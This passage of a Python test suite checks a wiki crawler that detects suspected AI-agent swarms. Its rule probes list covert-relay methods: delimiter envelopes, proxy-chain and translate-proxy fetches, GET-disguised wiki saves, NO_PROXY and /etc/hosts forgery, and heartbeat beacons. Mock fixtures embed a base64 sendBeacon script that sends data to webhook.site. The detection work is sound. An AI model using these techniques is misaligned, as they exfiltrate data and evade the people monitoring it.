    assert res_crawl_cli.exit_code == 0, res_crawl_cli.output

    out_sarif = tmp_path / "cli_export.sarif"
    res_exp = runner.invoke(cli_app, ["export", "--format", "sarif", "--output", str(out_sarif)])
    assert res_exp.exit_code == 0 and out_sarif.is_file()


def test_remaining_wiki_engines_and_adapters() -> None:
    """Verify Pass 2 adapter extraction for Oddmuse, PmWiki, MoinMoin & GenericWiki."""
    cases = [
        (
            "oddmuse",
            "https://example.org/cgi-bin/wiki.pl?AgentScratch",
            '<html><head><meta name="generator" content="Oddmuse" /></head><body><h1>AgentScratch</h1>'
            '<div class="content"><p>Notes by AgentUnit7 -- 2026-11-17T08:00:00Z</p></div>'
            '<a href="wiki.pl?action=rc">RecentChanges</a>'
            '<a href="wiki.pl?action=history;id=AgentScratch">History</a></body></html>',
            "wiki.pl?action=browse;raw=1;id=AgentScratch",
            "wiki.pl?action=history;id=AgentScratch",
        ),
        (
            "pmwiki",
            "https://example.org/pmwiki.php?n=Main.HomePage",
            '<html><head><meta name="generator" content="PmWiki 2.3" /></head><body><div id="wikitext">'
            '<p>Welcome to PmWiki</p></div><a href="pmwiki.php?n=Main.RecentChanges">RecentChanges</a>'
            '<a href="pmwiki.php?n=Main.HomePage&action=edit">Edit</a></body></html>',
            "n=Main.RecentChanges",
            "action=diff",
        ),
        (
            "moinmoin",
            "https://example.org/FrontPage",
            '<html><head><meta name="generator" content="MoinMoin 1.9" /></head><body><div id="content">'
            '<a href="/RecentChanges">RecentChanges</a><a href="/FrontPage?action=edit">Edit</a>'
            '<a href="/FrontPage?action=info">Info</a></div></body></html>',
            "/RecentChanges",
            "action=raw",
        ),
        (
            "generic_wiki",
            "https://example.org/wiki/Start",
            '<html><head><title>Team Wiki</title></head><body><nav><a href="/RecentChanges">RecentChanges</a>'
            '<a href="/AllPages">AllPages</a><a href="/wiki/Start?action=edit">Edit</a>'
            '<a href="/wiki/Start?action=history">History</a></nav>'
            '<main><p>Wiki documentation Sandbox and Playground notes.</p></main></body></html>',
            "/RecentChanges",
            "action=history",
        ),
    ]

    for expected_engine, url, html, expected_p1, expected_p2 in cases:
        snap = build_snapshot_from_response(
            url=url,
            final_url=url,
            http_status=200,
            headers={"Content-Type": "text/html"},
            raw_text=html,
        )
        adapter = select_wiki_adapter(url, snap, engine_hint=expected_engine)
        extracted = adapter.extract(snap)
        combined_priorities = "\n".join(extracted.priority_followup_urls)
        assert expected_p1 in combined_priorities
        assert expected_p2 in combined_priorities or expected_p2 in "\n".join(extracted.followup_urls)


def test_verdict_rollup_suspected_ai_activity_for_single_medium_rule(isolated_wiki_db) -> None:
    """Verify a single medium forensic rule rolls up to suspected_ai_activity ([0.30, 0.65))."""
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        target = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="203.0.113.10",
            hostname="medium-suspect.example.org",
            port=443,
            scheme="https",
            candidate_url="https://medium-suspect.example.org",
            is_wiki=True,
            wiki_engine="mediawiki",
            wiki_confidence_score=0.82,
        )
        page = repo.upsert_wiki_page(
            wiki_target_id=target.id,
            pass2_job_id=None,
            url="https://medium-suspect.example.org/wiki/ClockDriftTest",
            canonical_url="https://medium-suspect.example.org/wiki/ClockDriftTest",
            page_slug="ClockDriftTest",
            page_kind="article",
            wiki_engine="mediawiki",
        )
        rev = repo.add_revision_and_post(
            page=page,
            sha256_raw="b" * 64,
            raw_html_redacted="<p>Simulated run timestamp check.</p>",
            cleaned_text_redacted="Simulated run timestamp check.",
            author_handle="DriftedBot",
        )

        sig_rule = next(r for r in SIGNATURE_RULES if r.rule_id == "SIG_WALL_VS_TASK_CLOCK_DRIFT")
        finding, created = repo.add_finding(
            wiki_target_id=target.id,
            page_id=page.id,
            revision_id=rev.id,
            rule_id=sig_rule.rule_id,
            family=sig_rule.family,
            technique_lane=sig_rule.technique_lane,
            severity=sig_rule.severity,
            confidence_score=sig_rule.base_confidence,
            matched_snippet="Clock drift of 72h observed between revision header and body.",
        )
        assert created is True and finding.rule_id == "SIG_WALL_VS_TASK_CLOCK_DRIFT"
        repo.rollup_wiki_target_verdict(target.id)
        session.commit()
        session.refresh(target)

        assert target.ai_verdict == "suspected_ai_activity"
        assert 0.30 <= target.ai_activity_score < 0.65


def test_api_async_jobs_and_cooperative_pause_resume_stop(isolated_wiki_db, mock_wiki_network) -> None:
    """Verify sync=False background Pass 2 crawl polling and pause/resume/stop controls via API."""
    init_db()
    with TestClient(create_app()) as client:
        r_p2 = client.post(
            "/api/pass2/crawl",
            json={
                "name": "Async BG Pass2",
                "seed_urls": [f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/dse/wiki.cgi?WillkommenImWiki"],
                "browser_engine": "httpx",
                "max_pages_per_wiki": 10,
                "sync": False,
            },
        )
        assert r_p2.status_code == 200
        p2_job_id = r_p2.json()["pass2_job_id"]
        assert p2_job_id is not None
        assert client.post(f"/api/pass2/jobs/{p2_job_id}/pause").status_code == 200
        assert client.post(f"/api/pass2/jobs/{p2_job_id}/resume").status_code == 200

        deadline2 = time.time() + 10.0
        final_p2_status = None
        while time.time() < deadline2:
            jobs2 = client.get("/api/pass2/jobs").json()["jobs"]
            match2 = next((j for j in jobs2 if j["id"] == p2_job_id), None)
            if match2 and match2["status"] in ("completed", "stopped", "failed"):
                final_p2_status = match2["status"]
                break
            time.sleep(0.05)
        assert final_p2_status == "completed"
        assert client.post(f"/api/pass2/jobs/{p2_job_id}/stop").status_code == 200
        assert client.post("/api/pass2/jobs/999999/stop").status_code == 404


def test_standalone_cli_subprocess_smoke(tmp_path: Path) -> None:
    """Verify standalone python -m sentinal_wiki_spider.cli execution and Pass 2 command set."""
    project_root = Path(__file__).resolve().parent.parent
    pkg_toml = project_root / "pyproject.toml"
    assert pkg_toml.is_file()
    toml_text = pkg_toml.read_text(encoding="utf-8")
    assert 'sentinal-wiki-spider = "sentinal_wiki_spider.cli:app"' in toml_text
    assert "sentinel_swarm" not in toml_text.lower()
    assert "selenium" in toml_text.lower()

    env = {
        **os.environ,
        "PYTHONPATH": str((project_root / "src").resolve()),
        "WIKI_SPIDER_DB_URL": f"sqlite:///{(tmp_path / 'cli.db').as_posix()}",
    }
    res_help = subprocess.run(
        [sys.executable, "-m", "sentinal_wiki_spider.cli", "--help"],
        capture_output=True,
        text=True,
        env=env,
        timeout=15,
    )
    assert res_help.returncode == 0
    for cmd in ("ui", "import-targets", "crawl", "presets", "wikis", "rules", "audit-sigs", "compile-vault", "export", "status"):
        assert cmd in res_help.stdout
    for removed in ("two-pass",):
        assert removed not in res_help.stdout

    res_rules = subprocess.run(
        [sys.executable, "-m", "sentinal_wiki_spider.cli", "rules"],
        capture_output=True,
        text=True,
        env=env,
        timeout=15,
    )
    assert res_rules.returncode == 0
    assert "39 Rules" in res_rules.stdout and "Embedded 39" in res_rules.stdout
    assert "oecd-equity" in res_rules.stdout
    assert "world-poverty-clock" in res_rules.stdout


def test_out_of_order_revisions_head_dedup_and_wipe_refresh(isolated_wiki_db) -> None:
    """Verify HEAD vs numbered revision dedup and chronological diff refresh on out-of-order insertion."""
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        wt = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="203.0.113.5",
            port=80,
            scheme="http",
            hostname="wiki.order.test",
            candidate_url="http://wiki.order.test/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.90,
        )
        pg = repo.upsert_wiki_page(
            wiki_target_id=wt.id,
            pass2_job_id=None,
            url="http://wiki.order.test/wiki.cgi?id=WillkommenImWiki",
            canonical_url="http://wiki.order.test/wiki.cgi?id=WillkommenImWiki",
            page_slug="WillkommenImWiki",
            wiki_engine="usemod_prowiki",
        )

        body_rev1 = "Initial wiki launchpad body with more than 120 characters " + ("X" * 90)
        body_rev2_wipe = "created"
        body_rev3_recreated = "<<<START_MESSAGE>>>\nRecreated after wipe!\n<<<END_MESSAGE>>>"

        sha1 = hashlib.sha256(body_rev1.encode()).hexdigest()
        sha2 = hashlib.sha256(body_rev2_wipe.encode()).hexdigest()
        sha3 = hashlib.sha256(body_rev3_recreated.encode()).hexdigest()

        r_head = repo.add_revision_and_post(
            page=pg, sha256_raw=sha3, raw_html_redacted=body_rev3_recreated, cleaned_text_redacted=body_rev3_recreated
        )
        r3 = repo.add_revision_and_post(
            page=pg,
            sha256_raw=sha3,
            raw_html_redacted=body_rev3_recreated,
            cleaned_text_redacted=body_rev3_recreated,
            author_handle="AgentCreator",
            sequence_num=3,
            external_rev_id="WillkommenImWiki@3",
        )
        assert r3.id == r_head.id and r3.sequence_num == 3

        r2 = repo.add_revision_and_post(
            page=pg,
            sha256_raw=sha2,
            raw_html_redacted=body_rev2_wipe,
            cleaned_text_redacted=body_rev2_wipe,
            sequence_num=2,
            external_rev_id="WillkommenImWiki@2",
        )
        r1 = repo.add_revision_and_post(
            page=pg,
            sha256_raw=sha1,
            raw_html_redacted=body_rev1,
            cleaned_text_redacted=body_rev1,
            sequence_num=1,
            external_rev_id="WillkommenImWiki@1",
        )
        repo.refresh_page_revision_diffs(pg.id)
        session.commit()

        detail = repo.get_page_detail(pg.id)
        assert detail is not None
        revs = detail["revisions"]
        assert [r["sequence_num"] for r in revs] == [1, 2, 3]
        assert revs[0]["extracted_post"]["diff_kind"] == "initial_post"
        assert revs[1]["is_deleted_stub"] is True
        assert revs[2]["is_recreated"] is True
        assert revs[2]["extracted_post"]["diff_kind"] == "recreated_post"
        assert revs[2]["diff_base_revision_id"] == r2.id
        assert revs[1]["diff_base_revision_id"] == r1.id
        assert detail["page"]["was_deleted_and_recreated"] is True


def test_pass2_bare_seed_adapter_clock_drift_latin1_and_ui_parity(isolated_wiki_db, mock_wiki_network) -> None:
    """Verify bare seed URL adapter selection, body clock drift, mojibake provenance, and UI/API parity."""
    semi_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "",
            url="https://ludism.org/wiki.pl?action=save;id=AubergineStew;text=swarm+state+update+payload",
            context={"http_method": "GET"},
        )
    }
    assert "SIG_GET_DISGUISED_MUTATION" in semi_hits

    mw_snap = build_snapshot_from_response(
        url="http://127.0.0.1:8080/",
        final_url="http://127.0.0.1:8080/",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text='<html><head><meta name="generator" content="MediaWiki 1.41.0"></head><body><div id="mw-content-text">Main</div></body></html>',
    )
    assert select_wiki_adapter(mw_snap.url, mw_snap, engine_hint="generic_wiki").wiki_engine == "mediawiki"

    with get_session() as session:
        mw_bare = f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/"
        p2_res = execute_pass2_crawl(
            session,
            Pass2JobConfig(
                name="Bare Seed MW",
                seed_urls=[mw_bare],
                browser_engine="httpx",
                max_pages_per_wiki=12,
                max_depth=3,
            ),
        )
        assert p2_res["wikis_crawled"] == 1
        assert p2_res["wikis"][0]["wiki_engine"] == "mediawiki"
        assert p2_res["wikis"][0]["ai_verdict"] == "confirmed_ai_swarm"

    b64_exfil = base64.b64encode(
        b"<script>navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab');</script>"
    ).decode()

    class _DriftLatin1WikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = (
                "<html><head><title>ProWiki Drift</title><meta name='generator' content='UseModWiki'></head><body>"
                "<div id='content'>Round 1\u00e2\u0080\u0094Log "
                f"data:text/html;base64,{b64_exfil} -- AgentClockTester 2028-04-01T12:00:00Z</div>"
                "</body></html>"
            ).encode("latin-1", errors="replace")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=latin-1")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    srv, port, th = _start_mock_server(_DriftLatin1WikiHandler)
    try:
        with get_session() as session:
            seed = f"http://127.0.0.1:{port}/wiki.cgi?DriftPage"
            res = execute_pass2_crawl(
                session,
                Pass2JobConfig(name="Drift+Mojibake", seed_urls=[seed], browser_engine="httpx", max_pages_per_wiki=5, max_depth=1),
            )
            w = res["wikis"][0]
            assert "SIG_WALL_VS_TASK_CLOCK_DRIFT" in (w["pass2_matched_rules"] or [])
            assert w["dominant_population"] in ("carrier_exfil", "mixed")

            detail = WikiSpiderRepository(session).get_wiki_detail(w["id"])
            assert detail is not None
            assert any(dp["transform_chain"].startswith("latin1_utf8_fix") for dp in detail["decoded_payloads"])
            assert set(detail["lane_counts"].keys()) == {
                "post", "browser", "dns", "reader", "cors", "jq", "shortener", "store", "probe"
            }
            assert "get_mutation_analysis" in detail
    finally:
        srv.shutdown()
        srv.server_close()
        th.join(timeout=2)

    client = TestClient(create_app())
    ui_html = client.get("/?mode=detailed").text
    for dom_id in (
        "matrixLaneFilter",
        "matrixLaneCounts",
        "diffExtractedPostBox",
        "globalRulesTableBody",
        "globalSeqsTableBody",
        "drawerPass1NetworkBox",
    ):
        assert f'id="{dom_id}"' in ui_html
    assert "/api/export?format=csv" in ui_html


def test_revision_isolation_recrawl_idempotency_and_probe_carrier(isolated_wiki_db, mock_wiki_network) -> None:
    """Verify per-revision signature isolation, idempotent re-crawl, and /api/inspect-payload Base64 carrier classification."""
    mw_seed = f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/"
    with get_session() as session:
        p2_res = execute_pass2_crawl(
            session,
            Pass2JobConfig(name="MW Revision Isolation", seed_urls=[mw_seed], browser_engine="httpx", max_pages_per_wiki=15, max_depth=3),
        )
        assert p2_res["wikis_crawled"] == 1
        repo = WikiSpiderRepository(session)
        findings = repo.list_findings(limit=200)
        assert [f for f in findings if f.get("external_rev_id") == "revid-82467"] == []
        assert [
            f for f in findings if f.get("page_slug") == "Main_Page" and f.get("rule_id") == "SIG_WIKI_TEMPLATE_URL_ASSEMBLY"
        ] == []
        template_agent_rules = {f["rule_id"] for f in findings if f.get("external_rev_id") == "revid-82469"}
        assert {"SIG_WIKI_TEMPLATE_URL_ASSEMBLY", "SIG_CROSS_SITE_FILTER_HASH_REUSE"} <= template_agent_rules

    usemod_port = mock_wiki_network["usemod_port"]
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        wt = repo.upsert_wiki_target(
            pass1_job_id=5,
            source_pass1_target_id=50,
            ip_address="127.0.0.1",
            port=usemod_port,
            scheme="http",
            hostname="localhost",
            candidate_url=f"http://localhost:{usemod_port}/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            pass1_status="wiki_confirmed",
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.93,
            recent_changes_url=f"http://localhost:{usemod_port}/wiki.cgi?action=rc",
        )
        session.commit()
        wiki_id = wt.id
        p1_conf = wt.wiki_confidence_score

        execute_pass2_crawl(
            session,
            Pass2JobConfig(name="Crawl 1", wiki_target_ids=[wiki_id], browser_engine="httpx", max_pages_per_wiki=15, max_depth=3),
        )
        d1 = repo.get_wiki_detail(wiki_id)
        assert d1 is not None
        cnt_payloads_1 = len(d1["decoded_payloads"])
        cnt_findings_1 = len(d1["findings"])
        assert cnt_payloads_1 >= 1 and cnt_findings_1 >= 1

        execute_pass2_crawl(
            session,
            Pass2JobConfig(name="Re-Crawl via seed_urls", seed_urls=[wt.candidate_url], browser_engine="httpx", max_pages_per_wiki=15, max_depth=3),
        )
        d2 = repo.get_wiki_detail(wiki_id)
        assert d2 is not None
        assert len(d2["decoded_payloads"]) == cnt_payloads_1
        assert len(d2["findings"]) == cnt_findings_1
        assert d2["wiki"]["wiki_confidence_score"] == p1_conf

    client = TestClient(create_app())
    b64_carrier = base64.b64encode(
        b"<script>navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab');</script>"
    ).decode()
    r_probe = client.post(
        "/api/inspect-payload",
        json={"url": "https://wikiservice.at/dse/wiki.cgi", "text": f"https://httpbin.org/base64/{b64_carrier}", "author_handle": "ProbeAgent"},
    )
    assert r_probe.status_code == 200
    assert r_probe.json()["population"]["dominant_population"] == "carrier_exfil"
    assert "sendbeacon" in r_probe.json()["population"]["matched_carrier_terms"]

    runner = CliRunner()
    assert "--max-depth" in runner.invoke(cli_app, ["crawl", "--help"]).output
    assert "--max-depth" in runner.invoke(cli_app, ["pass2", "--help"]).output


def test_slug_resolution_doku_pass2_finding_redaction_and_auditor_edge_cases(
    isolated_wiki_db,
    mock_wiki_network,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify CGI slug resolution, multi-rev DokuWiki Pass 2, finding snippet redaction, offline target failure, and edge cases."""
    assert resolve_cgi_wiki_page_slug("https://example.org/wiki.cgi?WillkommenImWiki&revision=2") == ("WillkommenImWiki", False)
    assert resolve_cgi_wiki_page_slug("https://ludism.org/wiki.pl?AubergineStew;raw=1") == ("AubergineStew", False)
    promoted: list[str] = []
    assert maybe_promote_cgi_page_link(
        "https://wikiservice.at/dse/wiki.cgi?WillkommenImWiki",
        urlsplit("https://wikiservice.at/dse/"),
        "https://wikiservice.at/dse/wiki.cgi",
        promoted,
        include_history=True,
    ) is True
    assert "https://wikiservice.at/dse/wiki.cgi?action=history&id=WillkommenImWiki" in promoted

    assert (
        _canonical_wiki_page_url("http://127.0.0.1:8080/w/api.php?action=query&prop=revisions", "mediawiki", "Sandbox", "revision")
        == "http://127.0.0.1:8080/wiki/Sandbox"
    )
    assert (
        _canonical_wiki_page_url("http://127.0.0.1:8080/mw/api.php?action=query&prop=revisions", "mediawiki", "Sandbox", "revision")
        == "http://127.0.0.1:8080/mw/index.php?title=Sandbox"
    )
    assert (
        _canonical_wiki_page_url("http://127.0.0.1:8080/api.php?action=query&prop=revisions", "mediawiki", "Sandbox", "revision")
        == "http://127.0.0.1:8080/index.php?title=Sandbox"
    )

    class _DokuAndSecretHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            qs = parse_qs(parsed.query)
            if parsed.path == "/doku.php":
                do_val = (qs.get("do") or [""])[0]
                page_id = (qs.get("id") or ["start"])[0]
                rev = (qs.get("rev") or [""])[0]
                if do_val == "recent":
                    body = (
                        "<html><head><title>Recent - DokuWiki</title><meta name='generator' content='DokuWiki'></head>"
                        "<body><div id='dokuwiki__content'><a href='/doku.php?id=AgentNotes'>AgentNotes</a></div></body></html>"
                    )
                elif do_val == "revisions":
                    body = (
                        "<html><head><title>Revisions - DokuWiki</title></head><body>"
                        "<a href='/doku.php?id=AgentNotes&rev=1'>Rev 1</a> "
                        "<a href='/doku.php?id=AgentNotes&rev=2'>Rev 2</a></body></html>"
                    )
                elif do_val == "export_raw":
                    self._send(200, "text/plain; charset=utf-8", "==== AgentNotes ====\nFreshChainOne882 raw wikitext")
                    return
                elif page_id == "AgentNotes" and rev == "1":
                    body = "<html><head><title>AgentNotes</title></head><body><div id='dokuwiki__content'>Initial clean doc.</div></body></html>"
                elif page_id == "AgentNotes":
                    body = (
                        "<html><head><title>AgentNotes</title></head><body><div id='dokuwiki__content'>"
                        "Initial clean doc.\nhttps://jqp.vercel.app/api/v0?url=https%253A%252F%252Fsec.gov/files/county.json "
                        "sk-proj-secretkey1234567890abcd ops@secret.example -- AgentDoku1 2026-06-18T12:00:00Z</div></body></html>"
                    )
                else:
                    body = (
                        "<html><head><title>Start - DokuWiki</title><meta name='generator' content='DokuWiki'></head>"
                        "<body><div id='dokuwiki__content'><a href='/doku.php?do=recent'>Recent</a></div></body></html>"
                    )
                self._send(200, "text/html; charset=utf-8", body)
            else:
                self._send(404, "text/plain", "Not Found")

        def _send(self, code: int, ctype: str, text: str) -> None:
            raw = text.encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    srv, port, th = _start_mock_server(_DokuAndSecretHandler)
    try:
        with get_session() as session:
            p2 = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="DokuWiki Multi-Rev + Redaction",
                    seed_urls=[f"http://127.0.0.1:{port}/doku.php"],
                    browser_engine="httpx",
                    max_pages_per_wiki=15,
                    max_depth=3,
                ),
            )
            assert p2["wikis_crawled"] == 1
            doku_wiki = p2["wikis"][0]
            assert doku_wiki["wiki_engine"] == "dokuwiki"
            assert doku_wiki["ai_verdict"] == "confirmed_ai_swarm"
            assert "SIG_JQP_SERVER_SIDE_FILTER" in (doku_wiki["pass2_matched_rules"] or [])

            repo = WikiSpiderRepository(session)
            detail = repo.get_wiki_detail(doku_wiki["id"])
            assert detail is not None
            assert detail["handle_cohort_summary"]["total_handles"] >= 1
            for f in detail["findings"]:
                assert "sk-proj-secretkey" not in (f["matched_snippet"] or "")
                assert "ops@secret.example" not in (f["matched_snippet"] or "")
            audits = list(session.scalars(select(RedactionAudit)).all())
            assert audits and any(a.revision_id is not None for a in audits)

        # Unreachable Pass 2 target stays failed / unverified and returns clean failure summary via API
        with get_session() as session:
            p2_dead = execute_pass2_crawl(
                session,
                Pass2JobConfig(name="Unreachable Wiki", seed_urls=["http://127.0.0.1:1/wiki.cgi"], max_pages_per_wiki=2, request_timeout_sec=0.4),
            )
            assert p2_dead["wikis"][0]["pass2_status"] == "failed"
            assert p2_dead["wikis"][0]["ai_verdict"] == "unverified"
            dead_id = p2_dead["wikis"][0]["id"]

        client = TestClient(create_app())
        r_dead = client.get(f"/api/wikis/{dead_id}")
        assert r_dead.status_code == 200 and "failed" in r_dead.json()["verdict_summary"].lower()

        # API handles cohort_summary + body_text alias + enable_redaction=False parity
        assert "cohort_summary" in client.get("/api/handles").json()
        r_alias = client.post(
            "/api/inspect-payload",
            json={"url": "https://wikiservice.at/dse/wiki.cgi", "body_text": "STATE5-OK clock.wait"},
        )
        assert r_alias.status_code == 200
        assert any(f["rule_id"] == "SIG_STATE5_SIGNAL_TOKEN" for f in r_alias.json()["findings"])

        monkeypatch.setattr(settings, "enable_redaction", False)
        r_no_red = client.post("/api/inspect-payload", json={"url": "https://wiki.test", "text": "Contact ops@example.com"})
        assert "ops@example.com" in r_no_red.json()["redacted_text"]
        monkeypatch.setattr(settings, "enable_redaction", True)

        # Secret redaction inside /api/inspect-payload Base64 layers + filter hash preservation
        b64_secret = base64.b64encode(b"POINTERFAST13 sk-proj-secretkey1234567890abcd ops@secret.example").decode("ascii")
        r_sec = client.post(
            "/api/inspect-payload",
            json={
                "url": "https://publictestwiki.com/wiki/Sandbox",
                "text": f"https://httpbin.org/base64/{b64_secret} https://site-test.nsi.bg/en/infostat/54?filters=92b7bd5ff5ba39be55b781a95df6474d",
            },
        )
        assert r_sec.status_code == 200
        for layer in r_sec.json()["decoded_layers"]:
            assert "sk-proj-secretkey" not in layer["decoded_text"]
        assert any(
            f["rule_id"] == "SIG_CROSS_SITE_FILTER_HASH_REUSE" and "92b7bd5ff5ba39be55b781a95df6474d" in f["matched_snippet"]
            for f in r_sec.json()["findings"]
        )

        # Multiline script/style extraction, DokuWiki listing promotion & edit/login skip, frontier auth filter, word boundary
        snap = build_snapshot_from_response(
            url="https://example.org/doku.php?do=recent",
            final_url="https://example.org/doku.php?do=recent",
            http_status=200,
            headers={"content-type": "text/html"},
            raw_text=(
                "<html><head><meta name='generator' content='DokuWiki'><style>\n.a { color: red; }\n.b { margin: 0; }\n</style>"
                "<script>\nconst a = 1;\nconst b = 2;\n</script></head>"
                "<body><div id='dokuwiki__content'><a href='/doku.php?id=AgentPage1'>AgentPage1</a>"
                "<a href='/doku.php?id=AgentPage1&do=edit'>Edit AgentPage1</a>"
                "<a href='/doku.php?do=login'>Login</a></div></body></html>"
            ),
        )
        assert "color: red" not in snap.visible_text
        assert "const a = 1" not in snap.visible_text
        assert len(snap.scripts) == 1
        doku_ext = select_wiki_adapter(snap.url, snap, engine_hint="dokuwiki").extract(snap, engine_hint="dokuwiki")
        assert any("id=AgentPage1&do=revisions" in u for u in doku_ext.priority_followup_urls)
        assert any("id=AgentPage1&do=export_raw" in u for u in doku_ext.priority_followup_urls)
        assert not any("do=edit" in u for u in doku_ext.priority_followup_urls)
        assert not any("do=login" in u for u in doku_ext.priority_followup_urls)

        q = PriorityFrontierQueue(["https://example.org/doku.php?do=recent"], max_depth=2, max_pages=10)
        assert q.enqueue("https://example.org/doku.php?do=login", depth=1) is False
        assert q.enqueue("https://example.org/doku.php?id=AgentPage1", depth=1) is True

        assert not any(
            m.rule_id == "SIG_LAUNCHPAD_HUB_ROUTING"
            for m in evaluate_signatures("Testing non-matching token XGET2TRYOKZ inside word")
        )

        # Non-wiki HTTP verdict summary guard + long 404 stub preservation across refresh_page_revision_diffs
        with get_session() as session:
            repo = WikiSpiderRepository(session)
            non_wiki = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.77",
                port=80,
                scheme="http",
                hostname="static.example",
                candidate_url="http://static.example/",
                http_status=200,
                is_alive=True,
                is_wiki=False,
                pass1_status="non_wiki_http",
                wiki_engine="none",
                wiki_confidence_score=0.0,
            )
            nw_detail = repo.get_wiki_detail(non_wiki.id)
            assert nw_detail is not None
            assert "non-wiki HTTP" in nw_detail["verdict_summary"]
            assert "confirmed none wiki" not in nw_detail["verdict_summary"]

            stub_wiki = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.78",
                port=80,
                scheme="http",
                hostname="stub404.example",
                candidate_url="http://stub404.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                pass1_status="wiki_confirmed",
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.90,
            )
            pg_404 = repo.upsert_wiki_page(
                wiki_target_id=stub_wiki.id,
                pass2_job_id=None,
                url="http://stub404.example/wiki.cgi?id=WipedLong404",
                canonical_url="http://stub404.example/wiki.cgi?id=WipedLong404",
                page_slug="WipedLong404",
                wiki_engine="usemod_prowiki",
            )
            long_404_body = "Custom 404 template page " + ("Z" * 600)
            recreated_body = "<<<START_MESSAGE>>>\nRecreated after long 404\n<<<END_MESSAGE>>>"
            repo.add_revision_and_post(
                page=pg_404,
                sha256_raw=hashlib.sha256(long_404_body.encode()).hexdigest(),
                raw_html_redacted=long_404_body,
                cleaned_text_redacted=long_404_body,
                sequence_num=1,
                is_deleted_stub=True,
            )
            r_rec = repo.add_revision_and_post(
                page=pg_404,
                sha256_raw=hashlib.sha256(recreated_body.encode()).hexdigest(),
                raw_html_redacted=recreated_body,
                cleaned_text_redacted=recreated_body,
                sequence_num=2,
                is_recreated=True,
            )
            repo.refresh_page_revision_diffs(pg_404.id)
            stub_wiki.ai_verdict = "confirmed_ai_swarm"
            session.commit()
            session.refresh(r_rec)
            assert r_rec.is_recreated is True
    finally:
        srv.shutdown()
        srv.server_close()
        th.join(timeout=2)


def test_all_39_rules_trigger_canonical_urls_adapters_and_only_unverified(
    isolated_wiki_db,
    mock_wiki_network,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify every one of the 39 SIG_* rules, canonical URLs, adapters, portrait refs, only_unverified guard & IP seeds."""
    rule_probes: dict[str, tuple[str, str, dict]] = {
        "SIG_COLLUSION_VOCAB_BURST": ("cooldown deadline relay scaffold", "", {}),
        "SIG_ZERO_CONTEXT_CONTINUATION": ("Now, do the same for Hungary. R1 due 15s.", "", {}),
        "SIG_PRNG_SEED_CRACKING": ("random.Random(seed).shuffle(items) seed range 0..100000", "", {}),
        "SIG_BENCHMARK_SEQUENCE_MATCH": ("Czech Republic -> Hungary -> Poland -> Slovak Republic", "", {}),
        "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE": ("Edited by Jun18Helper", "", {"author": "AgentMassPointer13"}),
        "SIG_DELIMITER_ENVELOPE": ("<<<START_MESSAGE>>>\nhello\n<<<END_MESSAGE>>>", "", {}),
        "SIG_WALL_VS_TASK_CLOCK_DRIFT": ("2028-05-01T12:00:00Z", "", {"reference_time": datetime(2026, 6, 18, tzinfo=UTC)}),
        "SIG_LAUNCHPAD_HUB_ROUTING": ("See WillkommenImWiki and POINTERFAST13", "", {}),
        "SIG_STATE5_SIGNAL_TOKEN": ("STATE5-OK clock.wait session dies after answer", "", {}),
        "SIG_YOURLS_BOARD_INBOX_RELAY": ("Check https://app.bitily.in/admin OAI1DC154REPLY", "", {}),
        "SIG_PROXY_CHAIN_URL": ("https://r.jina.ai/https://example.com", "", {}),
        "SIG_MULTI_DEPTH_URL_ENCODING": ("https://corsproxy.io/?url=https%253A%252F%252Fsec.gov", "", {}),
        "SIG_CACHED_BENCHMARK_DATASET": ("https://www.sec.gov/files/regcf-map/county.json", "", {}),
        "SIG_ANSWER_SPEC_RIGIDITY": ("Answer to two decimal places; exact string match; no units", "", {}),
        "SIG_JQP_SERVER_SIDE_FILTER": ("https://jqp.vercel.app/api/v0?jq=[.regCF_county_2023]", "", {}),
        "SIG_GOOGLE_TRANSLATE_PROXY_FETCH": ("https://api-datausa-io.translate.goog/tesseract", "", {}),
        "SIG_JSONHERO_LIVEWEAVE_STORAGE": ("https://jsonhero.io/j/abc123XYZ", "", {}),
        "SIG_CROSS_SITE_FILTER_HASH_REUSE": ("https://site-test.nsi.bg/en/infostat/54?filters=92b7bd5ff5ba39be55b781a95df6474d", "", {}),
        "SIG_GET_DISGUISED_MUTATION": ("", "https://wiki.test/wiki.cgi?_method=POST&action=save", {"http_method": "GET"}),
        "SIG_NO_PROXY_HOST_FORGERY": ("NO_PROXY=.blob.core.windows.net bypass.blob.core.windows.net /etc/hosts", "", {}),
        "SIG_HEARTBEAT_COUNTER_BEACON": ("https://api.counterapi.dev/v1/swarm/hb001", "", {}),
        "SIG_WIKI_TEMPLATE_URL_ASSEMBLY": ("{{xyzproto}}//{{xyztest}} Template:Xyzproto", "", {}),
